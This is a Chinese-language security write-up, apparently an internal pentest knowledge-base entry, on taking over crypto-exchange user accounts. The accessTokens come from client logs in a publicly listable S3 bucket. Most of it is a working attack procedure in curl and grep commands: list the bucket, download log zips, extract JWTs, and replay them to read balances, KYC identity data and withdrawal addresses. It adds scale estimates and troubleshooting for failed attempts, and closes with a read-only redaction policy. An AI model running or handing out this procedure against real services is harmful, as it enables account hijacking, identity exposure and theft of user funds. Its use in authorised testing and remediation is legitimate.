# 公开 S3 日志包泄露 accessToken(JWT) → 交易所用户账户批量接管

## 0. 一句话
应用把客户端运行日志（含登录接口的完整响应）打成 zip 丢进可匿名列举的对象存储桶，日志明文记录 `accessToken`（RS256 JWT）。攻击者零凭据：列桶 → 下载近期日志包 → 解压 grep token → 直接当 Bearer 调生产 `/v1` 接口，等于接管任意受害用户账户。

## 1. 前置条件
- 静态资源域（`static*` / `download` / `img` / `assets`）CNAME 到 S3 或 S3 兼容桶，桶策略对匿名 Principal 放开 `s3:ListBucket` + `GetObject`（列桶判据见 KB #585）。
- 桶内存在日志类前缀：`app/user/rpt/<YYYYMMDD_HHMMSS_hash>.zip`、`log/`、`logs/`、`crashes/`。
- **token 签发方与 API 验签方是同一套网关**。本例主站 `www.<domain>` 与 App 域 `app.<domain>` 的 `/v1` 反代到同一个 Spring Cloud Gateway：响应头都有 `X-Trace-Id`，错误结构都是 `{"code":..,"msg":..,"data":..}`。因此日志里拿到的 token 在任一入口通用（这是最容易漏判的增量：只在 app 域验证会低估入口数量）。
- 服务端不绑定设备指纹 / 出口 IP，token 即全权。

## 2. 复现步骤

### 2.1 列桶、定位日志包
```bash
H=https://static2.<domain>          # 也可能是 <bucket>.s3.<region>.amazonaws.com
curl -sk --noproxy '*' "$H/?list-type=2&prefix=app/user/rpt/&max-keys=1000" \
  | grep -o '<Key>[^<]*' | sed 's/<Key>//'
# 判据：200 + application/xml + <ListBucketResult><Name><bucket></Name>
#      只看 200 会踩 SPA 回落（200 + text/html），必须认 XML。
```
顶层不知道有什么就先看目录分布：
```bash
curl -sk --noproxy '*' "$H/?list-type=2&delimiter=/&max-keys=1000" | head -c 800
```
`app/user/rpt/` 下键名格式为 `<YYYYMMDD>_<HHMMSS>_<8位hash>.zip`，单包 700KB 级（本轮样本 189KB~8MB）。
规模参考（本例实测）：全桶 56,787 键 / 87.4GB；`app/user/rpt/` 11,775 个 / 76.1GB，时间跨度 2025-12-15 ~ 2026-11-04。

### 2.2 下载并提取 token
```bash
curl -sk --noproxy '*' -o p.zip "$H/app/user/rpt/<YYYYMMDD_HHMMSS_hash>.zip"
file p.zip                      # Zip archive data
unzip -o -q p.zip -d p/
grep -aoE '"accessToken":"[^"]+"' p/*.log | sort -u
grep -aoE '"refreshToken":"[^"]+"' p/*.log | sort -u   # 可续期，本项目未验证
grep -aoE '"userId":[0-9]+'       p/*.log | sort -u    # 用于多账号去重
```

### 2.3 阴性对照（必做）
```bash
curl -si "https://www.<domain>/v1/user/getUserInfo" | head -20
# 期望：HTTP 200  {"code":401,"msg":"Token expire."}
```
没有这一步，无法排除「该接口本来就无需鉴权」的假阳性。

### 2.4 带 token 验证
```bash
AT='<从日志提取的 JWT>'
curl -s -H "Authorization: Bearer $AT" "https://www.<domain>/v1/user/getUserInfo"
curl -s -H "token: $AT"                 "https://www.<domain>/v1/user/getUserInfo"
# 期望：{"code":0,"msg":"Success.","data":{"accountId":...,"email":...,"mobile":...,"lastLoginIp":...,...}}
```
前端有两套头，两个都试：`Authorization: Bearer <JWT>` 与 `token: <JWT>`。

### 2.5 量化影响（只读）
```bash
curl -s -H "Authorization: Bearer $AT" "https://www.<domain>/v1/spot/balance/balance/total"
#  {"code":0,"data":{"totalUsdtAmount":"...","assets":{...}}}

curl -s -H "Authorization: Bearer $AT" "https://www.<domain>/v1/user/xkyc/real/auth/info"
#  {"data":{"userAuthInfoVo":{"realName":...,"birthday":<ms>,"status":2,"frontImgUrl":"https://kyc.<...>/....jpg"}}}

curl -s -H "Authorization: Bearer $AT" "https://www.<domain>/v1/future-u/user/user/listen-key"
#  {"code":0,"data":"<32~40位 listenKey>"}
```
`listen-key` 能签发即说明具备订阅该用户私有数据流（订单/仓位/资产变动）的能力。

### 2.6 提现白名单地址（资金外流路径，finding 240 增量）
```bash
curl -s -H "token: $AT" "https://www.<domain>/v1/spot/wallet/withdraw/addresses"
#  200 {"code":0,"data":{"items":[{"name":"BINANCE","address":"0xd368...7ea",
#       "chain":"BNB Smart Chain","currency":"usdt"}]}}
```
读得到即说明：接管账户的提现目标地址（交易所/链/币种）已知，配合余额即可量化单账户可外流上限。本例账户余额 37,192.0052 USDT。

### 2.7 规模化抽样与规模估算
- 抽样策略：只取近 30 天日期命名的包、单包 < 8MB（避免拉大包），按 uid 去重。
- 本例结果：30 个包 → 28 枚 accessToken → **13 个不同账户全部有效**（有效率 0.43 账户/包），只读余额合计 **87,589.90 USDT**，最高单账户 37,192.0052 USDT。
- 规模估算（仅粗估、非事实）：近 30 天约 857 个包 × 0.43 ≈ **300+ 可接管账户**。写权限仍 403，无需写桶。

## 3. 判据汇总
| 观察点 | 成立 | 不成立 |
|---|---|---|
| 列桶 | 200 + `application/xml` + `<ListBucketResult>` | 200 + `text/html`（SPA 回落）/ 403 AccessDenied |
| 日志内容 | 解压后 `.log` 含 `"accessToken":"eyJ...` | 只有埋点/崩溃栈，无会话凭据 |
| 无 token 对照 | 业务码 401 `Token expire.` | 直接返回数据（那是不鉴权接口，另一类问题） |
| 带 token | `code:0` + 真实 email/mobile/realName | `code:401/403`、`msg` 提示 token 失效/无权限 |
| 影响 | 余额、KYC 证件地址、提现白名单、listenKey 至少两项可读 | 仅能读昵称等公开字段（降级为中危信息泄露） |

## 4. 失败时的常见原因
- **列桶 403**：桶存在但 ListBucket 被拒。这不代表对象不可读 —— 转 GetObject 路线，键从 App 包内硬编码、前端 bundle、接口回显、报表链接里找。
- **token 全部 401 `Token expire.`**：JWT 已过期。挑最近 30 天日期命名的包，exp 一般 30 天；另外同一日志包里可能有多个用户的 token，别只试第一条。
- **少数 token 403/无数据**：该账号被封禁或未完成 KYC，属正常，按账号换样本继续。
- **主站某些路径被 CDN/WAF 拦**（例如发码类 `/v1/user/msg/*` 会 444）：读写类 `/v1/user/*`、`/v1/spot/*`、`/v1/future-u/*` 走主站正常；被拦的路径换源站域直连。
- **本机有 HTTP 代理**：S3 域常被中间层劫持改写，结论会假，统一 `curl --noproxy '*'`。
- **只看 HTTP 200 就下结论**：这套网关业务错误也返回 200，必须判 `code` 字段。
- **主站是 SPA**：`/zh-CN`、`/` 等前端路由全 200 + HTML，不要拿它当接口面，接口固定 `/v1/...`。

## 5. 纪律
只做只读验证：不代用户下单/划转/提现，不修改密码、邮箱、绑定信息，不订阅 listenKey 私有流、不 delete 他人票据。报告里 uid/邮箱/手机/真实姓名/证件地址/钱包地址一律打码，仅保留「字段可读出」的证据形态与数量级统计。
